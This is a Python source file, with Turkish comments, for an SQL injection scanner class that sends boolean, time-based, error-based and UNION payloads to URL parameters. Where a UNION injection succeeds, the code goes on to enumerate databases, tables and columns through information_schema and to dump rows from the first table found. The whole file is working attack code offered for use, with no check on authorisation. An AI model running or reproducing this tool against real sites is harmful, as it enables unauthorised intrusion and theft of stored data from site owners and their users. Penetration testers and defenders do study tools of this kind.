import requests
import re
import time
import logging
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
import urllib.parse

logger = logging.getLogger(__name__)

class SQLiScanner:
    def __init__(self):
        self.timeout = 15
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        })
        
        # Gelismis payloadlar - SQLMap benzeri
        self.payloads = [
            # Boolean-based blind
            "' AND '1'='1",
            "' AND '1'='2",
            "1' AND '1'='1",
            "1' AND '1'='2",
            "1 AND 1=1",
            "1 AND 1=2",
            "' OR '1'='1",
            "' OR '1'='2",
            "1' OR '1'='1",
            "1' OR '1'='2",
            
            # Numeric
            "1 OR 1=1--",
            "1 OR 1=2--",
            "1' OR '1'='1'--",
            "1' OR '1'='2'--",
            
            # MySQL specific
            "1' AND SLEEP(0)--",
            "1' AND SLEEP(3)--",
            "1' AND BENCHMARK(1000000,MD5(1))--",
            
            # Union-based
            "1' UNION SELECT NULL--",
            "1' UNION SELECT NULL,NULL--",
            "1' UNION SELECT NULL,NULL,NULL--",
            "1' UNION SELECT NULL,NULL,NULL,NULL--",
            "1' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
            "1' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--",
            
            # Order by
            "1' ORDER BY 1--",
            "1' ORDER BY 2--",
            "1' ORDER BY 3--",
            "1' ORDER BY 4--",
            "1' ORDER BY 5--",
            "1' ORDER BY 10--",
            "1' ORDER BY 20--",
            
            # Error-based
            "'",
            "''",
            "1'",
            "' AND 1=CONVERT(int,(SELECT @@version))--",
            "' AND 1=CAST((SELECT @@version) AS int)--",
            
            # Stacked queries
            "1'; WAITFOR DELAY '00:00:03'--",
            "1'; SELECT SLEEP(3)--",
        ]
        
        self.error_patterns = [
            r"SQL syntax.*MySQL",
            r"Warning.*mysql_",
            r"MySQLSyntaxErrorException",
            r"valid MySQL result",
            r"check the manual that corresponds to your MySQL",
            r"PostgreSQL.*ERROR",
            r"Warning.*pg_",
            r"valid PostgreSQL result",
            r"Npgsql\.",
            r"Driver.*SQL.*Server",
            r"OLE DB.*SQL Server",
            r"SQL Server.*Driver",
            r"Warning.*mssql_",
            r"Microsoft SQL Native Client error",
            r"ODBC SQL Server Driver",
            r"SQLServer JDBC Driver",
            r"Oracle error",
            r"Oracle.*Driver",
            r"Warning.*oci_",
            r"Warning.*ora_",
            r"Unclosed quotation mark",
            r"quoted string not properly terminated",
        ]
    
    def test_url(self, url):
        logger.info(f"Testing URL: {url}")
        results = {
            'vulnerable': False,
            'vulnerabilities': [],
            'databases': [],
            'tables': [],
            'columns': [],
            'data': [],
            'test_count': 0,
            'duration': 0,
            'column_count': 0
        }
        
        start_time = time.time()
        
        try:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            
            if not params:
                return {'error': 'URL parametresi bulunamadi', 'vulnerable': False}
            
            for param_name in params.keys():
                logger.info(f"Testing parameter: {param_name}")
                
                # 1. Error-based test (en hizli)
                vuln = self._test_error_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                
                # 2. Boolean-based test
                vuln = self._test_boolean_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                
                # 3. Time-based test
                vuln = self._test_time_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                
                # 4. Union-based test ve data extraction
                vuln = self._test_union_based(url, param_name)
                if vuln:
                    results['vulnerable'] = True
                    results['vulnerabilities'].append(vuln)
                    results['column_count'] = vuln.get('columns', 0)
                    
                    # UNION calisiyor, simdi veri cek!
                    logger.info(f"Union injection found! Extracting data...")
                    
                    # Database bilgisi cek
                    dbs = self._extract_databases(url, param_name, vuln.get('columns', 2))
                    if dbs:
                        results['databases'] = dbs
                        logger.info(f"Found databases: {dbs}")
                        
                        # Ilk database'in tablolarini cek
                        if dbs:
                            tables = self._extract_tables(url, param_name, vuln.get('columns', 2), dbs[0])
                            if tables:
                                results['tables'] = tables
                                logger.info(f"Found tables: {tables}")
                                
                                # Ilk tablo'nun kolonlarini cek
                                if tables:
                                    columns = self._extract_columns(url, param_name, vuln.get('columns', 2), dbs[0], tables[0])
                                    if columns:
                                        results['columns'] = columns
                                        logger.info(f"Found columns: {columns}")
                                        
                                        # Veri cek (DUMP)
                                        data = self._dump_data(url, param_name, vuln.get('columns', 2), dbs[0], tables[0], columns)
                                        if data:
                                            results['data'] = data
                                            logger.info(f"Dumped {len(data)} rows")
                
                results['test_count'] += len(self.payloads)
            
            results['duration'] = time.time() - start_time
            return results
            
        except Exception as e:
            logger.error(f"Test error: {e}")
            return {'error': str(e), 'vulnerable': False, 'duration': time.time() - start_time}
    
    def _test_boolean_based(self, url, param_name):
        try:
            # Normal istek - baseline
            normal_response = self.session.get(url, timeout=self.timeout)
            normal_length = len(normal_response.content)
            
            # Test 1: Numeric (tırnak yok)
            true_payload = "55 AND 1=1"
            test_url = self._inject_payload(url, param_name, true_payload)
            true_response = self.session.get(test_url, timeout=self.timeout)
            true_length = len(true_response.content)
            
            false_payload = "55 AND 1=2"
            test_url = self._inject_payload(url, param_name, false_payload)
            false_response = self.session.get(test_url, timeout=self.timeout)
            false_length = len(false_response.content)
            
            # Eger True ve False farkli ise ZAFIYET VAR!
            if true_length != false_length and true_response.status_code == 200:
                return {
                    'type': 'Boolean-based Blind (Numeric)',
                    'parameter': param_name,
                    'payload': true_payload,
                    'confidence': 'High',
                    'details': f'True: {true_length}B, False: {false_length}B'
                }
            
            # Test 2: String-based (tirnak ile)
            true_payload = "1' AND '1'='1"
            test_url = self._inject_payload(url, param_name, true_payload)
            true_response = self.session.get(test_url, timeout=self.timeout)
            true_length = len(true_response.content)
            
            false_payload = "1' AND '1'='2"
            test_url = self._inject_payload(url, param_name, false_payload)
            false_response = self.session.get(test_url, timeout=self.timeout)
            false_length = len(false_response.content)
            
            if true_length != false_length and true_response.status_code == 200:
                return {
                    'type': 'Boolean-based Blind (String)',
                    'parameter': param_name,
                    'payload': true_payload,
                    'confidence': 'High',
                    'details': f'True: {true_length}B, False: {false_length}B'
                }
        except:
            pass
        return None
    
    def _test_error_based(self, url, param_name):
        try:
            error_payloads = ["'", "1'", "\"1", "1\""]
            
            for payload in error_payloads:
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                for pattern in self.error_patterns:
                    match = re.search(pattern, response.text, re.IGNORECASE)
                    if match:
                        return {
                            'type': 'Error-based',
                            'parameter': param_name,
                            'payload': payload,
                            'confidence': 'High',
                            'error': match.group(0)[:150]
                        }
        except:
            pass
        return None
    
    def _test_time_based(self, url, param_name):
        try:
            # Normal istek - baseline
            start = time.time()
            self.session.get(url, timeout=self.timeout)
            normal_time = time.time() - start
            
            # SLEEP payload
            sleep_payload = "1' AND SLEEP(5)--"
            test_url = self._inject_payload(url, param_name, sleep_payload)
            
            start = time.time()
            try:
                self.session.get(test_url, timeout=self.timeout)
            except requests.Timeout:
                pass
            sleep_time = time.time() - start
            
            # Eger 5 saniye veya daha fazla bekledi ise zafiyet var
            if sleep_time >= 4.5:  # 5 saniye SLEEP
                return {
                    'type': 'Time-based Blind',
                    'parameter': param_name,
                    'payload': sleep_payload,
                    'confidence': 'High',
                    'details': f'Normal: {normal_time:.2f}s, Sleep: {sleep_time:.2f}s'
                }
        except:
            pass
        return None
    
    def _test_union_based(self, url, param_name):
        try:
            # ORDER BY ile sutun sayisini bul
            col_count = self._find_column_count(url, param_name)
            
            # Eger ORDER BY calismadiysa, UNION ile direkt dene (1-10 sutun)
            if col_count == 0:
                logger.info("ORDER BY failed, trying direct UNION...")
                for test_cols in range(1, 11):
                    nulls = ','.join(['NULL'] * test_cols)
                    
                    for prefix in ["55", "55'", "1'"]:
                        payload = f"{prefix} UNION SELECT {nulls}"
                        test_url = self._inject_payload(url, param_name, payload)
                        
                        try:
                            response = self.session.get(test_url, timeout=self.timeout)
                            
                            if response.status_code == 200 and len(response.content) > 10000:
                                logger.info(f"UNION SUCCESS with {test_cols} columns!")
                                return {
                                    'type': 'Union-based',
                                    'parameter': param_name,
                                    'payload': payload,
                                    'confidence': 'High',
                                    'columns': test_cols
                                }
                        except:
                            continue
            
            elif col_count > 0:
                logger.info(f"Found {col_count} columns")
                
                # UNION SELECT ile test et - hem numeric hem string
                nulls = ','.join(['NULL'] * col_count)
                
                for prefix in ["55", "55'", "1'"]:
                    payload = f"{prefix} UNION SELECT {nulls}--"
                    test_url = self._inject_payload(url, param_name, payload)
                    
                    try:
                        response = self.session.get(test_url, timeout=self.timeout)
                        
                        if response.status_code == 200 and len(response.content) > 1000:
                            return {
                                'type': 'Union-based',
                                'parameter': param_name,
                                'payload': payload,
                                'confidence': 'High',
                                'columns': col_count
                            }
                    except:
                        continue
        except:
            pass
        return None
    
    def _find_column_count(self, url, param_name):
        """ORDER BY ile sutun sayisini bul"""
        # Hem numeric hem string-based dene
        for prefix in ["55", "55'", "1'"]:
            for i in range(1, 21):
                payload = f"{prefix} ORDER BY {i}--"
                test_url = self._inject_payload(url, param_name, payload)
                
                try:
                    response = self.session.get(test_url, timeout=self.timeout)
                    
                    # Eger hata yoksa bu sutun var
                    if response.status_code == 200 and len(response.content) > 1000:
                        continue
                    else:
                        # Hata verdi, onceki sutun sayisi dogru
                        if i > 1:
                            return i - 1
                        break
                except:
                    if i > 1:
                        return i - 1
                    break
        
        return 0
    
    def _extract_databases(self, url, param_name, col_count):
        databases = []
        try:
            # MySQL: information_schema.schemata
            payload_parts = ['NULL'] * col_count
            payload_parts[0] = 'schema_name'
            payload_str = ','.join(payload_parts)
            
            # Hem numeric hem string dene
            for prefix in ["55", "55'", "1'"]:
                payload = f"{prefix} UNION SELECT {payload_str} FROM information_schema.schemata--"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code != 200:
                    continue
                
                # Database isimlerini bul
                db_pattern = r'\b([a-zA-Z0-9_]{3,64})\b'
                matches = re.findall(db_pattern, response.text)
                
                common = ['information_schema', 'mysql', 'performance_schema', 'sys', 'test', 'phpmyadmin']
                seen = set()
                
                for match in matches:
                    if match.lower() not in common and match not in seen:
                        databases.append(match)
                        seen.add(match)
                        if len(databases) >= 10:
                            break
                
                # Eger database bulunduysa dongu'den cik
                if databases:
                    break
            
            return databases
        except Exception as e:
            logger.error(f"Extract databases error: {e}")
            return []
    
    def _extract_tables(self, url, param_name, col_count, database):
        tables = []
        try:
            payload_parts = ['NULL'] * col_count
            payload_parts[0] = 'table_name'
            payload_str = ','.join(payload_parts)
            
            # Veritabani adini encode et
            db_encoded = database.replace("'", "\\'")  
            
            # Hem numeric hem string dene
            for prefix in ["55", "55'", "1'"]:
                payload = f"{prefix} UNION SELECT {payload_str} FROM information_schema.tables WHERE table_schema='{db_encoded}'--"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code != 200:
                    continue
                
                table_pattern = r'\b([a-zA-Z0-9_]{2,64})\b'
                matches = re.findall(table_pattern, response.text)
                
                seen = set()
                for match in matches:
                    if match not in seen and len(match) > 1:
                        tables.append(match)
                        seen.add(match)
                        if len(tables) >= 20:
                            break
                
                # Eger table bulunduysa dongu'den cik
                if tables:
                    break
            
            return tables
        except Exception as e:
            logger.error(f"Extract tables error: {e}")
            return []
    
    def _extract_columns(self, url, param_name, col_count, database, table):
        columns = []
        try:
            payload_parts = ['NULL'] * col_count
            payload_parts[0] = 'column_name'
            payload_str = ','.join(payload_parts)
            
            db_encoded = database.replace("'", "\\'") 
            table_encoded = table.replace("'", "\\'") 
            
            # Hem numeric hem string dene
            for prefix in ["55", "55'", "1'"]:
                payload = f"{prefix} UNION SELECT {payload_str} FROM information_schema.columns WHERE table_schema='{db_encoded}' AND table_name='{table_encoded}'--"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code != 200:
                    continue
                
                col_pattern = r'\b([a-zA-Z0-9_]{2,64})\b'
                matches = re.findall(col_pattern, response.text)
                
                seen = set()
                for match in matches:
                    if match not in seen and len(match) > 1:
                        columns.append(match)
                        seen.add(match)
                        if len(columns) >= 15:
                            break
                
                # Eger column bulunduysa dongu'den cik
                if columns:
                    break
            
            return columns
        except Exception as e:
            logger.error(f"Extract columns error: {e}")
            return []
    
    def _dump_data(self, url, param_name, col_count, database, table, columns):
        data = []
        try:
            # Ilk 3 kolonu cek (performans icin)
            cols_to_dump = columns[:min(3, len(columns))]
            
            payload_parts = ['NULL'] * col_count
            # Kolonlari CONCAT ile birlestir
            concat_cols = ',0x3a,'.join(cols_to_dump)  # 0x3a = ':'
            payload_parts[0] = f"CONCAT({concat_cols})"
            payload_str = ','.join(payload_parts)
            
            db_encoded = database.replace("'", "\\'") 
            table_encoded = table.replace("'", "\\'") 
            
            # Hem numeric hem string dene
            for prefix in ["55", "55'", "1'"]:
                payload = f"{prefix} UNION SELECT {payload_str} FROM {db_encoded}.{table_encoded} LIMIT 10--"
                test_url = self._inject_payload(url, param_name, payload)
                response = self.session.get(test_url, timeout=self.timeout)
                
                if response.status_code != 200:
                    continue
                
                # Veri satirlarini bul - ':' ile ayrilmis
                data_pattern = r'([a-zA-Z0-9_@\.-]+:[a-zA-Z0-9_@\.-]+(?::[a-zA-Z0-9_@\.-]+)?)'
                matches = re.findall(data_pattern, response.text)
                
                seen = set()
                for match in matches:
                    if match not in seen:
                        row_data = match.split(':')
                        if len(row_data) >= 2:
                            row = {}
                            for i, col_name in enumerate(cols_to_dump):
                                if i < len(row_data):
                                    row[col_name] = row_data[i]
                            data.append(row)
                            seen.add(match)
                            if len(data) >= 10:
                                break
                
                # Eger data bulunduysa dongu'den cik
                if data:
                    break
            
            return data
        except Exception as e:
            logger.error(f"Dump data error: {e}")
            return []
    
    def _inject_payload(self, url, param_name, payload):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if param_name in params:
            params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        new_url = urlunparse((parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment))
        return new_url
